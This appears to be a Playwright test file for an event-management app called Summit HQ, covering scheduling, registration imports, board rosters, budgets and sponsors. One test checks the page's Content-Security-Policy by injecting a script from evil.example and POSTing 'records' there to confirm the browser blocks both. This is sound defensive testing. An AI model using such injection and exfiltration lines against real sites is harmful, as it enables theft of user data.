    const used = await page.evaluate(l => { const m = /^Seats in (.+) on (.+)$/.exec(l);
      const r = ROOMS().find(x => x.nm === m[1]), d = DAYS.find(x => x.label === m[2]);
      return [capAt(r, null, d.id), glRoomDay(r, d.id).cap]; }, lab);
    expect(used[0] === 180 && used[1] === 180, 'the capacity in force is not the day\'s seats: ' + used);
    /* only that day: another day of the same room keeps the chart */
    const room = lab.replace(/^Seats in /, '').replace(/ on [^ ]+$/, '');
    const other = boxes.find(b => b !== lab && b.indexOf('Seats in ' + room + ' on ') === 0);
    if (other) expect(await page.locator('.info-seats[aria-label="' + other + '"]').inputValue() === '', 'another day changed too: ' + other);
    /* saved with the room */
    await page.waitForTimeout(1500);
    const saved = await page.evaluate(async () => { const db = await window.claude.use('db');
      const d = (await db.doc('schedule/summits').get()).data(); return JSON.stringify(d && d.venues); });
    expect(/"seatsBy":\{"[a-z]+":\{"su":"[a-z]+","n":180\}/.test(saved || ''), 'the day\'s seats were not saved: ' + String(saved).slice(0, 200));
    /* clearing it brings the chart back */
    await again.fill(''); await again.press('Enter'); await page.waitForTimeout(1200);
    const back = page.locator('.info-seats[aria-label="' + lab + '"]');
    expect(await back.inputValue() === '' && await back.getAttribute('placeholder') === chart, 'clearing did not bring the chart number back');
    noErrors(s.errs); await s.close();
  });

  /* 50. CN-164 (Jonna, Dec 3, 2026): an incoming Board member waiting on the vote, not in Leadership HQ
        yet, is added by hand and stays on through Leadership HQ's refresh */
  await check('A Board member added by hand stays on until Leadership HQ lists them (CN-164)', async () => {
    const L = (name, company, termStart, termEnd) => ({ gtype: 'board', name, company, position: 'Director', status: 'active', termStart, termEnd });
    const store = { leaders: { docs: { 'leaders/a': L('Tim Bowler', 'ICE Mortgage Technology', '2024-01-01', '2027-12-31'),
      'leaders/c': L('Erin Dee', 'BankSouth Mortgage', '2027-01-01', '') } }, board: { docs: { 'board/nola': {} } } };
    const s = await open(opts({ store }));
    await s.page.evaluate(() => window.__hqGo('people')); await s.page.waitForTimeout(9000);
    await s.page.evaluate(() => window.__pane.open('people:boardOpen')); await s.page.waitForTimeout(1200);
    const add = async (n, c, d) => {
      await s.page.locator('#hq-pane button', { hasText: '+ Add a Board Member' }).click(); await s.page.waitForTimeout(500);
      await s.page.fill('#bd-addf .nm', n); await s.page.fill('#bd-addf .co', c); await s.page.fill('#bd-addf .dt', d);
      await s.page.locator('#bd-addf button[type=submit]').click(); await s.page.waitForTimeout(1500); };
    await add('Natalie Alexander', 'Willow Bend Mortgage Company', '2027-01-01');
    await add('Later Person', 'Some Co', '2027-03-01');
    let d = s.store.board.docs['board/nola'];
    const ids = () => (d.roster || []).map(b => b.i);
    expect(ids().includes('natalie-alexander') && !ids().includes('later-person') && d.adds && Object.keys(d.adds).length === 2,
      'the added member is not on the list, or one joining after the summit is: ' + ids().join(','));
    const nat = d.roster.find(b => b.i === 'natalie-alexander');
    expect(nat.c === 'Willow Bend Mortgage Company' && nat.e === '' && /Joining Jan 1, 2027/.test(nat.via || ''), 'her company, empty email or joining note is wrong: ' + JSON.stringify(nat));
    const t = await s.page.evaluate(() => document.getElementById('hq-pane').innerText);
    expect(/Natalie Alexander/.test(t) && /Joining Jan 1, 2027/.test(t), 'the card does not show her joining');
    noErrors(s.errs); await s.close();
    /* the next refresh from Leadership HQ keeps her */
    const s2 = await open(opts({ store: Object.assign({}, store, { board: { docs: { 'board/nola': JSON.parse(JSON.stringify(d)) } } }) }));
    await s2.page.evaluate(() => window.__hqGo('people')); await s2.page.waitForTimeout(9000);
    d = s2.store.board.docs['board/nola'];
    expect(ids().includes('natalie-alexander') && ids().includes('erin-dee') && ids().includes('timothy-j-bowler'), 'the refresh dropped her: ' + ids().join(','));
    /* taking her off keeps her off */
    await s2.page.evaluate(() => window.__pane.open('people:boardOpen')); await s2.page.waitForTimeout(1200);
    await s2.page.evaluate(() => { for (const b of document.querySelectorAll('#hq-pane .bd-n')) if (/Natalie Alexander/.test(b.textContent)) { b.closest('.bdrow').click(); return; } });
    await s2.page.waitForTimeout(1500);
    const tb = s2.page.locator('button', { hasText: 'Take Off This Summit' }).first();
    if (await tb.count()) { await tb.click(); await tb.click(); await s2.page.waitForTimeout(1500);
      d = s2.store.board.docs['board/nola'];
      expect(!ids().includes('natalie-alexander') && !(d.adds || {})['n|alexander'] && (d.off || {})['n|alexander'], 'taking her off did not stick: ' + ids().join(','));
    }
    noErrors(s2.errs); await s2.close();
  });

  /* 51. First Summit (Kelly, via Jonna, Dec 3, 2026): the daily import marks anyone with no earlier
        Summit registration, Kelly filters to them, and the Excel file carries the column */
  await check('The daily import marks First Summit, to filter and download', async () => {
    const H = 'registration_id,name,company,email,format,order_date,reg_revenue,title,company_type,paid_comp,member_class,meeting_id,meeting,meeting_date,status';
    const csv = [H,
      '1001,Ann Lender,Sample Bank,ann@bank.example,In-Person,2026-10-01,899.00,CTO,Independent Mortgage Bank,Paid,Member,82690,MISMO Winter Summit,2027-01-11,SHIPPED',
      '1002,Tom Tech,Tech Co,tom@tech.example,Virtual,2026-10-20,199.00,VP,Technology Solution Provider,Paid,Member,83115,MISMO Winter Summit Virtual,2027-01-11,SHIPPED',
      '1005,Cara Comer,Bank Two,CARA@two.example,In-Person,2026-10-22,899.00,VP,Independent Mortgage Bank,Paid,Member,82690,MISMO Winter Summit,2027-01-11,SHIPPED',
      '7001,Ann Lender,Sample Bank,Ann@Bank.example,Virtual,2026-07-01,199.00,CTO,Independent Mortgage Bank,Paid,Member,81727,MISMO Fall Summit Virtual,2026-08-24,SHIPPED',
      '7002,Cara Comer,Bank Two,cara@two.example,In-Person,2026-07-01,500.00,,Other,Paid,Member,81726,MISMO Fall Summit,2026-08-24,CANCELLED',
      '9001,Pat Prior,Sample Bank,pat@bank.example,In-Person,2025-10-01,799.00,CEO,Independent Mortgage Bank,Paid,Member,80957,MISMO Summit 2026 Winter,2026-01-12,SHIPPED'].join('\r\n');
    /* a list taken in before First Summit existed, from the same email: it is taken in again */
    const oldCols = ['registration_id', 'name', 'company', 'email', 'format', 'order_date', 'reg_revenue', 'category', 'title'];
    const store = { 'feed-registration-pull': { doc: { name: 'SummitHQ_Registration.csv', receivedAt: '2026-10-30T11:02:00Z', csv } },
      registration: { docs: { 'registration/nola': { weekly: [], files: { pull: { receivedAt: '2026-10-30T11:02:00Z' }, current: { by: 'Weekly Aptify pull' } },
        current: { cols: oldCols, rows: [['1001', 'Ann Lender', 'Sample Bank', 'ann@bank.example', 'In-Person', '2026-10-01', 899, 'Lender/Servicer', 'CTO']] } } } } };
    const s = await open(opts({ store }));
    await s.page.evaluate(() => window.__hqGo('reg')); await s.page.waitForTimeout(5000);
    const d = await s.page.evaluate(async () => { const db = await window.claude.use('db'); const x = await db.doc('registration/nola').get(); return x.exists ? x.data() : null; });
    const fi = d.current.cols.indexOf('first_summit'), ni = d.current.cols.indexOf('name');
    const marks = Object.fromEntries(d.current.rows.map(r => [r[ni], r[fi]]));
    expect(fi >= 0 && marks['Ann Lender'] === 'No' && marks['Tom Tech'] === 'Yes' && marks['Cara Comer'] === 'Yes',
      'First Summit is wrong (Ann came virtually in the Fall; Cara\'s Fall order was cancelled): ' + JSON.stringify(marks));
    const pi = d.prior.cols.indexOf('first_summit');
    expect(d.prior.rows[0][pi] === 'Yes', 'last year\'s list was not marked: ' + JSON.stringify(d.prior.rows[0]));
    /* the filter, the chip, and the Excel column */
    await s.page.evaluate(() => window.__hqGo('reg')); await s.page.waitForTimeout(1500);
    const fb = await s.page.evaluate(() => { const b = [...document.querySelectorAll('#rg-list .ws-seg button')].find(x => x.dataset.first === 'Yes'); const t = b && b.textContent; if (b) b.click(); return t; });
    await s.page.waitForTimeout(600);
    expect(fb === 'First Summit (2)', 'the First Summit filter is missing or miscounted: ' + fb);
    const shown = await s.page.$$eval('#rg-list tbody tr td:first-child', tds => tds.map(t => t.textContent));
    expect(shown.length === 2 && shown.every(x => /First Summit/.test(x)) && !shown.some(x => /Ann Lender/.test(x)), 'the filter does not show only first-timers: ' + shown.join(' | '));
    const [xl] = await Promise.all([s.page.waitForEvent('download', { timeout: 8000 }).catch(() => null),
      s.page.evaluate(() => { const b = [...document.querySelectorAll('#rg-list button')].find(x => x.textContent === 'Download Excel'); if (b) b.click(); return !!b; })]);
    if (xl) { const txt = require('fs').readFileSync(await xl.path()).toString('latin1');
      expect(/First Summit/.test(txt) && /Tom Tech/.test(txt) && !/Ann Lender/.test(txt) && /autoFilter ref="A1:J3"/.test(txt), 'the Excel file does not carry First Summit as filtered'); }
    else expect(false, 'nothing downloaded');
    noErrors(s.errs); await s.close();
  });

  /* 52. MISMO Money's forecast on the money tiles (Jonathan, Jonna, Dec 4, 2026) */
  await check('The money tiles show MISMO Money\'s budget', async () => {
    const files = {
      index: { docs: { 'summits/fc-reg': 'c-summits-x-0', 'summits/fc-spon': 'c-summits-x-0', 'financials/soa-mismo-2027': 'c-fin-x-0' } },
      'c-fin-x-0': { docs: { 'financials/soa-mismo-2027': { items: [
        { n: 'Events', s: 'R', m: { B: { 3: 147416.66, 8: 185416.66 } } }, { n: 'Event Registration Fees', s: 'R', m: { B: { 3: 94152.5, 8: 1 } } },
        { n: 'Events', s: 'E', m: { B: { 3: 999 } } }] } } },
      'c-summits-x-0': { docs: {
        'summits/fc-reg': { data: { forecasts: [{ id: '2027-winter', totalAmount: 94152.5 }, { id: '2027-spring', totalAmount: 1 }] } },
        'summits/fc-spon': { data: { years: [{ fy: 2027, series: { budget: 212250, forecastByMonth: { Jan: 70750, Jun: 70750, Sep: 70750 } },
          summits: [{ id: '2027-winter', budget: 65000, forecast: 65000, forecastByMonth: { Jan: 65000 } }] }] } } } } };
    let reads = 0, writes = 0;
    const s = await open(opts({ relay: async (r) => {
      const u = r.request().url(); if (!/\/financials\//.test(u)) return false;
      if (r.request().method() !== 'GET') { writes++; await r.fulfill({ status: 403, body: '{}' }); return true; }
      const f = u.split('/financials/data/')[1]; reads++;
      if (!files[f]) { await r.fulfill({ status: 404, body: '{}' }); return true; }
      await r.fulfill({ contentType: 'application/json', body: JSON.stringify({ data: files[f] }) }); return true; } }));
    await s.page.evaluate(() => window.__hqGo('reg')); await s.page.waitForTimeout(6000);
    const d = await s.page.evaluate(async () => { const db = await window.claude.use('db'); const x = await db.doc('registration/nola').get(); return x.exists ? x.data() : null; });
    const f = d && d.forecast;
    expect(f && f.reg === 94152.5 && f.spon === 135750 && f.sponOwn === 65000 && f.sponSeries === 70750 && f.total === 229902.5 && f.from === 'MISMO Money',
      'the forecast was not taken from MISMO Money: ' + JSON.stringify(f));
    expect(f && f.budFy === 2027 && f.budReg === 94152.5 && f.budSpon === 147416.66 && f.budTotal === 241569.16, 'the budget was not taken from the Statement of Activities: ' + JSON.stringify(f));
    await s.page.evaluate(async () => { const db = await window.claude.use('db'); const x = await db.doc('registration/nola').get(); const d = x.data();
      d.weekly = [{ summit_year: 2027, weeks_prior: 4, report_date: '2026-12-09', total_registered: 231, in_person: 189, virtual: 42, registration_revenue: 61920, sponsorships: 73500, registration_plus_sponsorships: 135420 }];
      await db.doc('registration/nola').set(d); });
    await s.page.reload(); await s.page.waitForTimeout(4000);
    await s.page.evaluate(() => window.__hqGo('reg')); await s.page.waitForTimeout(2500);
    const lines = await s.page.evaluate(() => [...document.querySelectorAll('#rg-tiles .ws-bud')].map(x => x.textContent));
    expect(lines.length === 3 && lines.every(t => /^Budget: /.test(t)) && lines.some(t => /\$147,417/.test(t)) && lines.some(t => /\$241,569/.test(t)),
      'the tiles do not show the budget: ' + JSON.stringify(lines));
    expect(reads >= 3 && !writes, 'MISMO Money was written to, or not read');
    noErrors(s.errs); await s.close();
  });

  /* 53. The page safety list (Content-Security-Policy, To Rock Solid summit-csp, CN-228, Dec 6, 2026).
         Every page names the only places it may load code from and send data to, so a script
         slipped in from outside can't run or send records anywhere. Fails if a page has no list,
         if the list lets code or data go anywhere else, or if the page itself trips it. */
  await check('Every page has its safety list (Content-Security-Policy) and keeps to it', async () => {
    const RELAY = 'https://rgvdi67cg27o5kcmiytcqbqnrm0hmztx.lambda-url.us-east-1.on.aws';
    const FLOWS = ['https://*.environment.api.powerplatform.com', 'https://*.logic.azure.com'];
    const bad = [];
    const pages = fs.readdirSync(ROOT).filter(f => f.endsWith('.html') && f !== 'help.html');
    for (const f of pages) {
      const html = fs.readFileSync(path.join(ROOT, f), 'utf8');
      const head = (html.match(/<head>([\s\S]*?)<\/head>/i) || [])[1] || '';
      const metas = head.match(/<meta http-equiv="Content-Security-Policy" content="([^"]+)">/gi) || [];
      if (metas.length !== 1) { bad.push(f + ': ' + (metas.length ? 'more than one safety list' : 'no safety list (Content-Security-Policy)')); continue; }
      /* before anything it governs: nothing but the charset line comes first */
      const first = head.search(/<script|<link|<style/i);
      if (first !== -1 && first < head.indexOf(metas[0])) bad.push(f + ': the safety list comes after a script, style or link');
      const pol = {}; metas[0].match(/content="([^"]+)"/)[1].split(';').map(x => x.trim()).filter(Boolean)
        .forEach(d => { const [k, ...v] = d.split(/\s+/); pol[k] = v; });
      if ((pol['default-src'] || []).join(' ') !== "'self'") bad.push(f + ": default-src is not 'self'");
      const scr = pol['script-src'] || [];
      if (!scr.length) bad.push(f + ': no script-src');
      if (scr.some(v => v === '*' || v === 'https:' || v === 'http:' || v === 'data:' || v === "'unsafe-eval'")) bad.push(f + ': script-src lets code come from anywhere: ' + scr.join(' '));
      const allowed = ["'self'", ...(f === 'index.html' ? [RELAY] : FLOWS)];
      const con = pol['connect-src'] || [];
      if (!con.length) bad.push(f + ': no connect-src');
      const extra = con.filter(v => !allowed.includes(v));
      if (extra.length) bad.push(f + ': connect-src lets data go somewhere not on the list: ' + extra.join(' '));
      if (!pol['base-uri'] || !pol['object-src'] || !pol['form-action']) bad.push(f + ': base-uri, object-src or form-action missing');
    }
    /* the main page keeps to its own list: every tab opens with nothing refused, and an
       outside script or a send to an outside place is refused */
    const s = await open(opts());
    for (const tab of ['ros', 'grid', 'gs', 'wk', 'people', 'reg', 'specs', 'resume', 'trunk', 'help']) {
      await s.page.evaluate(t => window.__hqGo(t), tab); await s.page.waitForTimeout(800);
    }
    if (s.csp.length) bad.push('index.html: the page tripped its own safety list:\n' + s.csp.join('\n'));
    const refused = await s.page.evaluate(async () => {
      const seen = [];
      document.addEventListener('securitypolicyviolation', e => seen.push(e.effectiveDirective + ' ' + e.blockedURI));
      const sc = document.createElement('script'); sc.src = 'https://evil.example/steal.js'; document.head.appendChild(sc);
      try { await fetch('https://evil.example/collect', { method: 'POST', body: 'records' }); } catch (e) {}
      await new Promise(r => setTimeout(r, 300));
      return seen;
    });
    if (!refused.some(x => /^script-src/.test(x) && /evil\.example/.test(x))) bad.push('index.html: an outside script was not refused');
    if (!refused.some(x => /^connect-src/.test(x) && /evil\.example/.test(x))) bad.push('index.html: sending to an outside place was not refused');
    noErrors(s.errs); await s.close();
    /* each public form opens with nothing refused */
    for (const f of pages.filter(f => f !== 'index.html')) {
      const t = await open(opts({ file: path.join(ROOT, f), settle: 1500 }));
      if (t.csp.length) bad.push(f + ': the page tripped its own safety list:\n' + t.csp.join('\n'));
      await t.close();
    }
    expect(!bad.length, bad.join('\n'));
  });

  /* 54. Last year's final on every report tile (Brian, Dec 9, 2026) */
  await check('Each report tile shows last year\'s final and how far along this year is', async () => {
    const row = (y, w, d, t, ip, v, rr, sp) => ({ summit_year: y, weeks_prior: w, report_date: d, summit: y + ' Winter Summit', total_registered: t, in_person: ip, virtual: v,
      registration_revenue: rr, sponsorships: sp, registration_plus_sponsorships: rr + sp, source: 'test' });
    const weekly = [row(2027, 5, '2026-12-04', 223, 183, 40, 59922, 73500), row(2027, 4, '2026-12-09', 231, 189, 42, 61920, 73500),
      row(2026, 4, '2025-12-12', 184, 154, 30, 52408, 95750), row(2026, -1, '', 328, 220, 108, 87751, 135750)];
    const s = await open(opts());
    await s.page.evaluate(async w => { const db = await window.claude.use('db'); await db.doc('registration/nola').set({ weekly: w, files: {} }); }, weekly);
    await s.page.reload(); await s.page.waitForTimeout(4000);
    await s.page.evaluate(() => window.__hqGo('reg')); await s.page.waitForTimeout(2500);
    const tiles = await s.page.evaluate(() => [...document.querySelectorAll('#rg-tiles .ws-tile')].map(t => ({ k: t.querySelector('.k').textContent, fin: (t.querySelector('.ws-fin') || {}).textContent || '' })));
    const want = { 'Total Registered': '328 · 70%', 'In-Person': '220 · 86%', 'Virtual': '108 · 39%', 'Registration Revenue': '$87,751 · 71%', 'Sponsorships': '$135,750 · 54%', 'Revenue + Sponsorship': '$223,501 · 61%' };
    const bad = Object.entries(want).filter(([k, v]) => { const t = tiles.find(x => x.k === k); return !t || t.fin !== 'Last year\u2019s final: ' + v; });
    expect(tiles.length === 6 && !bad.length, 'the tiles do not show last year\'s final: ' + JSON.stringify(tiles));
    noErrors(s.errs); await s.close();
  });

  /* 55. A segment can have more than one sponsor (Amy, Dec 9, 2026) */
  await check('A General Sessions segment takes more than one sponsor', async () => {
    const s = await open(opts());
    await s.page.evaluate(async () => { const db = await window.claude.use('db');
      await db.doc('schedule/gs-nola').set({ start: '09:00', end: '16:30', items: [
        { id: 'g1', kind: 'Welcome', title: 'Welcome & Sponsor Thank You', desc: '', dur: 10, web: true, sponsor: 'Dark Matter', people: [] }] }); });
    await s.page.waitForTimeout(3000); await s.page.reload(); await s.page.waitForTimeout(5000);
    await s.page.evaluate(() => window.__hqGo('gs')); await s.page.waitForTimeout(4000);
    let answer = '';
    s.page.on('dialog', d => d.accept(answer));
    const add = async name => { answer = name; await s.page.evaluate(() => { const sel = document.querySelector('#app-gs .gs-spon select'); sel.value = '__other'; sel.dispatchEvent(new Event('change', { bubbles: true })); }); await s.page.waitForTimeout(800); };
    await add('Guidehouse'); await add('Sample Co');
    const tags = () => s.page.evaluate(() => [...document.querySelectorAll('#app-gs .gs-spon .gs-sptag')].map(t => t.firstChild.textContent));
    expect(JSON.stringify(await tags()) === JSON.stringify(['Dark Matter', 'Guidehouse', 'Sample Co']), 'the three sponsors are not shown: ' + JSON.stringify(await tags()));
    /* the × takes one off */
    await s.page.evaluate(() => [...document.querySelectorAll('#app-gs .gs-spon .gs-sptag')].find(t => /Sample Co/.test(t.textContent)).querySelector('button').click());
    await s.page.waitForTimeout(6000);
    expect(JSON.stringify(await tags()) === JSON.stringify(['Dark Matter', 'Guidehouse']), 'the × did not take the sponsor off: ' + JSON.stringify(await tags()));
    const it = (((s.store.schedule || {}).docs || {})['schedule/gs-nola'] || {}).items[0];
    expect(it && it.sponsor === 'Dark Matter' && JSON.stringify(it.sponsors) === '["Dark Matter","Guidehouse"]', 'the sponsors were not saved: ' + JSON.stringify(it));
    const ws = (((((s.store['feed-website-agenda'] || {}).doc || {}).summits || {}).nola || {}).gs || {}).sessions || [];
    expect(ws[0] && ws[0].sponsor === 'Dark Matter' && JSON.stringify(ws[0].sponsors) === '["Dark Matter","Guidehouse"]', 'the website did not get both sponsors: ' + JSON.stringify(ws[0]));
    const lu = await s.page.evaluate(() => (document.querySelector('#app-gs .gs-lusp') || {}).textContent || '');
    expect(!lu || lu === 'Sponsored by Dark Matter and Guidehouse', 'the running order does not name both: ' + lu);
    noErrors(s.errs); await s.close();
  });

  /* 56. The header over a running order (CN-441, Dec 9, 2026) */
  await check('General Sessions and Workshop carry a header to the website', async () => {
    const s = await open(opts());
    await s.page.evaluate(async () => { const db = await window.claude.use('db');
      await db.doc('schedule/wk-nola').set({ start: '13:30', end: '17:00', head: { title: 'Test Workshop', sponsors: ['Dark Matter Technologies', 'Guidehouse'] }, items: [
        { id: 'w1', kind: 'Welcome', title: 'Welcome', desc: '', dur: 10, web: true, people: [] }] });
      await db.doc('schedule/gs-nola').set({ start: '09:00', end: '16:30', items: [
        { id: 'g1', kind: 'Welcome', title: 'Welcome', desc: '', dur: 10, web: true, people: [] }] }); });
    await s.page.waitForTimeout(3000); await s.page.reload(); await s.page.waitForTimeout(5000);
    await s.page.evaluate(() => window.__hqGo('wk')); await s.page.waitForTimeout(4000);
    await s.page.evaluate(() => window.__hqGo('gs')); await s.page.waitForTimeout(6000);
    const sm = ((((s.store['feed-website-agenda'] || {}).doc || {}).summits || {}).nola) || {};
    expect(sm.wk && sm.wk.title === 'Test Workshop' && sm.wk.start === '1:30 PM' && sm.wk.end === '5:00 PM' && JSON.stringify(sm.wk.sponsors) === '["Dark Matter Technologies","Guidehouse"]', 'wk header wrong: ' + JSON.stringify(sm.wk && { t: sm.wk.title, s: sm.wk.start, e: sm.wk.end, sp: sm.wk.sponsors }));
    expect(sm.gs && sm.gs.title === 'General Sessions' && sm.gs.start === '9:00 AM' && sm.gs.end === '4:30 PM' && JSON.stringify(sm.gs.sponsors) === '[]', 'gs header wrong: ' + JSON.stringify(sm.gs && { t: sm.gs.title, s: sm.gs.start, e: sm.gs.end }));
    noErrors(s.errs); await s.close();
  });

  /* 56. A tab running an older build than the one published saves nothing and asks to be refreshed (Jonna, Dec 10, 2026) */
  await check('An out-of-date tab saves nothing and asks to be refreshed', async () => {
    const feedPuts = s => s.puts.filter(n => n === 'feed-website-agenda').length;
    const save = s => s.page.evaluate(async () => { const db = await window.claude.use('db'); await db.doc('feeds/website-agenda').set({ updatedAt: 'x', summits: { nola: { name: 'Test' } } }).catch(() => {}); });
    /* the build published is this page's own: saving carries on */
    let s = await open(opts());
    await s.page.route('**/summit-hq/build.json*', r => r.fulfill({ contentType: 'application/json', body: JSON.stringify({ build: 'dev' }) }));
    expect(await s.page.evaluate(() => window.__hqBuild.mine()) === 'dev', 'the page has no build line');
    expect(await s.page.evaluate(() => window.__hqBuild.check()) === true, 'the same build was taken as out of date');
    save(s).catch(() => {}); await s.page.waitForTimeout(3000);
    expect(feedPuts(s) >= 1 && !(await s.page.$('#hq-stale')), 'a page on the published build did not save, or said to refresh');
    noErrors(s.errs); await s.close();
    /* a newer build is published: nothing is saved, and the page says to refresh */
    s = await open(opts());
    await s.page.route('**/summit-hq/build.json*', r => r.fulfill({ contentType: 'application/json', body: JSON.stringify({ build: 'abc123def456-200' }) }));
    expect(await s.page.evaluate(() => window.__hqBuild.check()) === false && await s.page.evaluate(() => window.__hqBuild.stale()), 'a newer published build was not noticed');
    const before = s.puts.length;
    save(s).catch(() => {}); await s.page.waitForTimeout(3000);
    await s.page.evaluate(async () => { const db = await window.claude.use('db'); await Promise.race([db.doc('schedule/gs-nola').set({ start: '09:00', items: [] }), new Promise(r => setTimeout(r, 1500))]); });
    await s.page.waitForTimeout(2000);
    expect(s.puts.length === before, 'an out-of-date tab still saved: ' + JSON.stringify(s.puts.slice(before)));
    const msg = await s.page.evaluate(() => (document.getElementById('hq-stale') || {}).textContent || '');
    expect(/Summit HQ was updated\. Refresh the page to keep saving\./.test(msg), 'the refresh message is missing: ' + msg);
    noErrors(s.errs); await s.close();
    /* build.json can't be read: saving carries on */
    s = await open(opts());
    await s.page.route('**/summit-hq/build.json*', r => r.fulfill({ status: 404, body: '' }));
    expect(await s.page.evaluate(() => window.__hqBuild.check()) === true, 'a missing build.json stopped saving');
    save(s).catch(() => {}); await s.page.waitForTimeout(3000);
    expect(feedPuts(s) >= 1, 'saving stopped when build.json could not be read');
    noErrors(s.errs); await s.close();
    /* every publish stamps the build into the page and into build.json */
    const wf = fs.readFileSync(path.join(ROOT, '.github/workflows/checks.yml'), 'utf8');
    const html = fs.readFileSync(path.join(ROOT, 'index.html'), 'utf8');
    expect(html.split('<meta name="hq-build" content="dev">').length === 2 && /Stamp the build/.test(wf) && /> build\.json/.test(wf), 'the publish does not stamp the build');
  });

  /* 57. Writing the website agenda keeps block fields this page doesn't set itself (Jonna, Dec 10, 2026) */
  await check('The website agenda keeps block fields a page does not know about', async () => {
    const s = await open(opts());
    await s.page.evaluate(async () => { const db = await window.claude.use('db');
      await db.doc('feeds/website-agenda').set({ updatedAt: 'x', summits: { nola: { name: 'Winter', gs: { label: 'General Sessions', future: 'keep this', sessions: [] } } } });
      await db.doc('schedule/gs-nola').set({ start: '09:00', end: '16:30', head: { title: 'General Sessions', sponsors: [] }, items: [
        { id: 'g1', kind: 'Keynote', title: 'The Year Ahead', desc: '', dur: 45, web: true, people: [] }] }); });
    await s.page.waitForTimeout(3000); await s.page.reload(); await s.page.waitForTimeout(5000);
    await s.page.evaluate(() => window.__hqGo('gs')); await s.page.waitForTimeout(6000);
    const gs = ((((s.store['feed-website-agenda'] || {}).doc || {}).summits || {}).nola || {}).gs || {};
    expect(gs.future === 'keep this' && gs.sessions && gs.sessions.length === 1 && gs.title === 'General Sessions' && gs.start === '9:00 AM',
      'a field the page does not set was wiped, or the block was not written: ' + JSON.stringify(gs).slice(0, 300));
    noErrors(s.errs); await s.close();
  });

  /* 58. Sponsor Intro is a role for a person on a segment (Amy, Dec 11, 2026) */
  await check('A person on a segment can be marked Sponsor Intro', async () => {
    const s = await open(opts());
    await s.page.evaluate(async () => { const db = await window.claude.use('db');
      await db.doc('people/si-spk').set({ i: 'si-spk', n: 'Erik Rowan', t: 'CEO', c: 'Sample Sponsor', st: { nola: { on: true, role: 'sponsor' } } });
      await db.doc('schedule/gs-nola').set({ start: '09:00', end: '16:30', items: [
        { id: 'g1', kind: 'Fireside Chat', title: 'Quantum Computing', desc: '', dur: 30, web: true, people: [{ id: 'si-spk', role: 'Speaker' }] }] }); });
    await s.page.waitForTimeout(3000); await s.page.reload(); await s.page.waitForTimeout(5000);
    await s.page.evaluate(() => window.__hqGo('gs')); await s.page.waitForTimeout(4000);
    const opts2 = await s.page.evaluate(() => { const sel = [...document.querySelectorAll('#app-gs select')].find(x => [...x.options].some(o => o.value === 'Moderator')); if (!sel) return null;
      const o = [...sel.options].map(x => x.value); sel.value = 'Sponsor Intro'; sel.dispatchEvent(new Event('change', { bubbles: true })); return o; });
    expect(opts2 && opts2.includes('Sponsor Intro'), 'Sponsor Intro is not offered: ' + JSON.stringify(opts2));
    await s.page.waitForTimeout(6000);
    const it = (((s.store.schedule || {}).docs || {})['schedule/gs-nola'] || {}).items[0];
    const ws = (((((s.store['feed-website-agenda'] || {}).doc || {}).summits || {}).nola || {}).gs || {}).sessions || [];
    expect(it && it.people[0].role === 'Sponsor Intro' && ws[0] && ws[0].people[0] && ws[0].people[0].role === 'Sponsor Intro',
      'Sponsor Intro was not saved or did not reach the website: ' + JSON.stringify({ it: it && it.people, ws: ws[0] && ws[0].people }));
    noErrors(s.errs); await s.close();
  });

  /* 59. Automatic accessibility scan (summit-a11y, Safety Worker, CN-475, Dec 12, 2026): axe-core reads
        each main page for WCAG A and AA problems (labels, names, keyboard use, contrast) and fails on any
        new one. Two known problems are listed in KNOWN until the design is changed: low-contrast grey
        text in the left menu and small notes, and the Notes header holding a button. Remove a rule from
        KNOWN once it is fixed, so it can never come back. */
  await check('Accessibility scan finds no new problems on the main pages', async () => {
    const KNOWN = ['color-contrast', 'nested-interactive'];
    const axeSrc = fs.readFileSync(require.resolve('axe-core/axe.min.js'), 'utf8');
    const s = await open(opts());
    await s.page.waitForTimeout(4000);
    await s.page.addScriptTag({ content: axeSrc });
    const bad = [];
    for (const pg of [null, 'gs', 'people', 'reg', 'trunk', 'sys']) {
      if (pg) { await s.page.evaluate(p => { try { window.__hqGo(p); } catch (e) {} }, pg); await s.page.waitForTimeout(2500); }
      const v = await s.page.evaluate(() => axe.run(document, { runOnly: ['wcag2a', 'wcag2aa'] }).then(r => r.violations.map(x => ({ id: x.id, n: x.nodes.length, t: x.nodes.slice(0, 3).map(n => n.target.join(' ')) }))));
      for (const x of v) if (!KNOWN.includes(x.id)) bad.push((pg || 'start') + ': ' + x.id + ' (' + x.n + ') ' + x.t.join(' | '));
    }
    expect(!bad.length, 'Accessibility problems:\n' + bad.join('\n'));
    noErrors(s.errs); await s.close();
  });

  /* 59. The add boxes aren't filled by the browser, and a name in Email stops the add (Amy, Dec 15, 2026) */
  await check('Add as a New Speaker refuses a name in the Email box', async () => {
    const s = await open(opts());
    s.page.on('dialog', d => d.accept());
    await s.page.evaluate(() => window.__hqGo('people')); await s.page.waitForTimeout(2500);
    await s.page.evaluate(() => window.__pane.open('people:lOpen')); await s.page.waitForTimeout(2500);
    const box = await s.page.evaluate(() => { const f = [...document.querySelectorAll('.addform')].find(x => /Add as a New Speaker/.test(x.textContent)); if (!f) return null;
      return [...f.querySelectorAll('input')].map(i => ({ type: i.type, ac: i.getAttribute('autocomplete'), name: i.name, keep: i.dataset.keep })); });
    expect(box && box.length === 4 && box.every(i => i.ac === 'off' && /^hq-/.test(i.name)) && box[1].type === 'email', 'the add boxes can still be filled by the browser: ' + JSON.stringify(box));
    const fill = (vals) => s.page.evaluate(v => { const f = [...document.querySelectorAll('.addform')].find(x => /Add as a New Speaker/.test(x.textContent));
      [...f.querySelectorAll('input')].forEach((i, k) => { i.value = v[k]; }); f.querySelector('button').click(); }, vals);
    await fill(['Bernardo Jordan', 'Leeann Walker', 'Mark Kleingers', 'Kathryn Williams']); await s.page.waitForTimeout(2500);
    let ppl = await s.page.evaluate(() => window.__people.all().map(p => p.n));
    expect(!ppl.includes('Bernardo Jordan'), 'a person was added with a name in the Email box');
    await fill(['Pat Newspeaker', 'pat@example.org', 'CTO', 'Sample Bank']); await s.page.waitForTimeout(3000);
    ppl = await s.page.evaluate(() => window.__people.all().filter(p => p.n === 'Pat Newspeaker').map(p => p.e));
    expect(ppl.length === 1 && ppl[0] === 'pat@example.org', 'a proper new speaker was not added: ' + JSON.stringify(ppl));
    noErrors(s.errs); await s.close();
  });

  /* 60. An emailed file goes on as the bio only when it names the speaker (Jonna, Dec 15, 2026) */
  await check('An emailed file that is not about the speaker waits instead of becoming their bio', async () => {
    const s = await open(opts());
    const b64 = t => Buffer.from(t, 'utf8').toString('base64');
